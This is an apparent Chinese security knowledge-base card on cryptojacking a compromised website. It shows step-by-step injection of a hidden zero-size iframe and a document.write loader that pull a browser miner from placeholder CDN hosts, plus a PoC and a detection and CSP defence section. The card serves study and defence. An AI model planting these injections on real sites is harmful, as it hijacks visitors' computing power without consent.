---
id: web-generic-site-hijack-hidden-iframe-js-cryptomining
title: 被控站点主页挂马：注入 0x0 隐藏 iframe 与 document.write 外链脚本加载前端 JS 矿机，用访客算力挖矿
type: scenario
domain: web
path: web/generic
technique: hidden-iframe-js-cryptomining-injection
tags:
- web
- cryptojacking
- browser-mining
- iframe
- javascript-injection
- webshell
- defacement
- integrity-monitoring
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1470
  verified_at: '2026-12-21T13:35:26+08:00'
  notes: 已对照原文主页插入代码核对：外链 iframe height=0 width=0 sRc 指向矿池页面 + document.write 写入外链 script（<\/script> 转义）与原文样本形态一致；原 CDN 域名、矿池地址已用 <cdn-host>/占位，卡内无 IOC；原文未给受影响版本，未设 affected_versions。
url: /docs/web/generic/web-generic-site-hijack-hidden-iframe-js-cryptomining/
draft: false
kb_aliases:
- 网页挂马 挖矿
- 主页注入挖矿脚本
- 隐藏 iframe 挖矿
- document.write 外链挖矿脚本
- 前端 JS 挖矿 注入
- cryptojacking 挂马
- 站点被黑 挖矿
---

## 一句话结论

攻击者拿到站点写权限（WebShell/后台）后，向 CMS 主页/模板 HTML 插入 `height=0 width=0` 的隐藏 `<iframe>` 指向矿池提供的挖矿页面，并用 `document.write` 动态写入外链 `<script src=".../hook.js">`；访客打开被篡改页面时浏览器加载前端 JS 矿机，用访客 CPU 给攻击者挖矿，被控站点只负责「挂马」。

## 原理

- **前端挖矿（cryptojacking）**：访客浏览器执行矿池下发的 JS/WASM 矿机脚本计算哈希，算力收益计入攻击者在矿池的账户；不需要在访客侧安装任何东西，也不需要攻击者服务器承担计算。
- **隐藏 iframe 挂载矿机页**：原文样本注入的代码为
  ```html
  <IfRAME height=0 width=0 sRc ="http://<cdn-host>/c"></IFRAME>
  ```
  iframe 宽高为 0 在页面上不可见，但浏览器仍会加载其 `src` 并执行其中脚本；该页面承载矿池提供的挖矿代码（原文样本的矿池地址为某公开矿池，脚本复用开源网页矿池代码）。
- **document.write 注入外链脚本**：
  ```html
  <script>var commandModuleStr = '<script src="https://<cdn-host>/hook.js" type="text/javascript"><\/script>';document.write(commandModuleStr);</script>
  ```
  外层脚本把一段 `<script src="https://<cdn-host>/hook.js">` 标签当字符串用 `document.write` 写进当前文档，由浏览器加载执行；字符串内的 `</script>` 写成 `<\/script>`，避免 HTML 解析器把内层结束标签当成外层 script 的结束。外链脚本与矿机页都放在云 CDN 域名上，便于随时更换、抗封禁。
- **为什么成立**：只要攻击者能写站点 HTML（WebShell、后台模板编辑、任意文件写），就能把第三方脚本注入到所有访客页面；浏览器的同源策略不限制 `<script src>` 与 iframe 加载跨域资源。页面被 CDN/缓存后，即使 WebShell 被清理，缓存里的挂马仍会继续对访客挖矿。
- **原文背景**：与挖矿蠕虫同源的攻击活动中，攻击者经 WebShell 向主机下发挖矿程序，同时在目标 CMS 主页插入前端挖矿代码，利用访问者算力挖矿；挂马手段覆盖多种脚本语言的不同站点。

## 触发条件

- 攻击者已获得站点文件或模板写权限（WebShell、后台编辑、任意文件写漏洞）。
- 被篡改的是有访客访问的页面（首页/公共模板/流量页）。
- 页面没有拦住外域脚本与 iframe 的 CSP（如 `script-src 'self'`、`frame-src 'none'`），访客能访问外链/矿池域名。
- 挖矿脚本与矿池在当时可用（公开矿池关停后需换用新矿池、自建前端矿机脚本或替换为其他 JS 载荷）。

## 利用步骤

1. 通过 WebShell/后台定位站点首页或公共模板文件（`index.php`、页脚模板、静态首页 HTML 等）。
2. 在 `</body>` 前插入隐藏 iframe 与 document.write 外链脚本（原文样本形态）：
   ```html
   <IfRAME height=0 width=0 sRc ="http://<cdn-host>/c"></IFRAME>
   <script>var commandModuleStr = '<script src="https://<cdn-host>/hook.js" type="text/javascript"><\/script>';document.write(commandModuleStr);</script>
   ```
3. 把矿机页（`/c`）与 `hook.js` 托管到云 CDN 域名，指向矿池（原文样本用某公开矿池）与攻击者钱包。
4. 用浏览器访问首页检查源码确认注入生效；观察 Network 是否加载外链脚本、是否向矿池端口发起连接、访客 CPU 是否升高。
5. 若站点有缓存层，清理缓存让挂马立即生效；事后可随时在 CDN 侧替换脚本。

## PoC

```html
<!-- 隐藏 iframe：加载矿池挖矿页面 -->
<iframe height="0" width="0" src="http://miner-page.example/c"></iframe>

<!-- document.write 注入外链脚本；<\/script> 防止提前闭合外层 script -->
<script>
var s = '<script src="https://cdn.example/hook.js" type="text/javascript"><\/script>';
document.write(s);
</script>
```

说明：`miner-page.example`/`cdn.example` 为占位；实际把矿机页与 JS 放在云 CDN 上。没有该站点写权限时此手法不成立；原文未给出矿池侧收益或完整流量数据。

## 变体与关联

- 关联 `[[web-generic-ios-landing-page-coinhive-browser-mining]]`：恶意落地页用 `document.writeln` 直接注入 CoinHive 矿工，属同一「浏览器挖矿」家族的独立落地页变体。
- 关联 `[[web-generic-wasm-browser-cryptojacking-js-probe-fallback]]`：探测 Wasm 后下发 `.wasm` 矿机、失败回退 JS 矿工。
- 关联 `[[defense-incident-response-rocke-miner-git-hfs-cron-bashf-bashg-termhost-ttps]]`：同类挖矿团伙也使用隐藏 iframe 挂马与假 Flash/Chrome 更新页。
- 变体：直接内联矿池脚本（`new CoinHive.Anonymous(siteKey).start()`）；`<script src>` 指向第三方 hook；文件感染器批量给 `*.html/*.htm` 追加 Coinhive 脚本。
- 边界：站点启用严格 CSP、广告拦截/矿池域名被封、矿池关停、访客设备性能弱或移动端省电模式时收益受限；WebShell 被清且缓存过期后挂马消失。

## 检测与防御

- 检测：首页/模板 HTML 出现 `width=0 height=0` 的 iframe、陌生外域 `<script src>`、`document.write` 拼接 script 标签；访客侧对矿池域名的连接；站点文件完整性基线对比。
- 防御：尽快清除 WebShell 并轮换后台/数据库凭据；部署 CSP（`script-src 'self'` 白名单、`frame-src 'none'`）；站点文件完整性监控与模板审计；在网关/DNS 层拦截已知挖矿脚本与矿池域名。
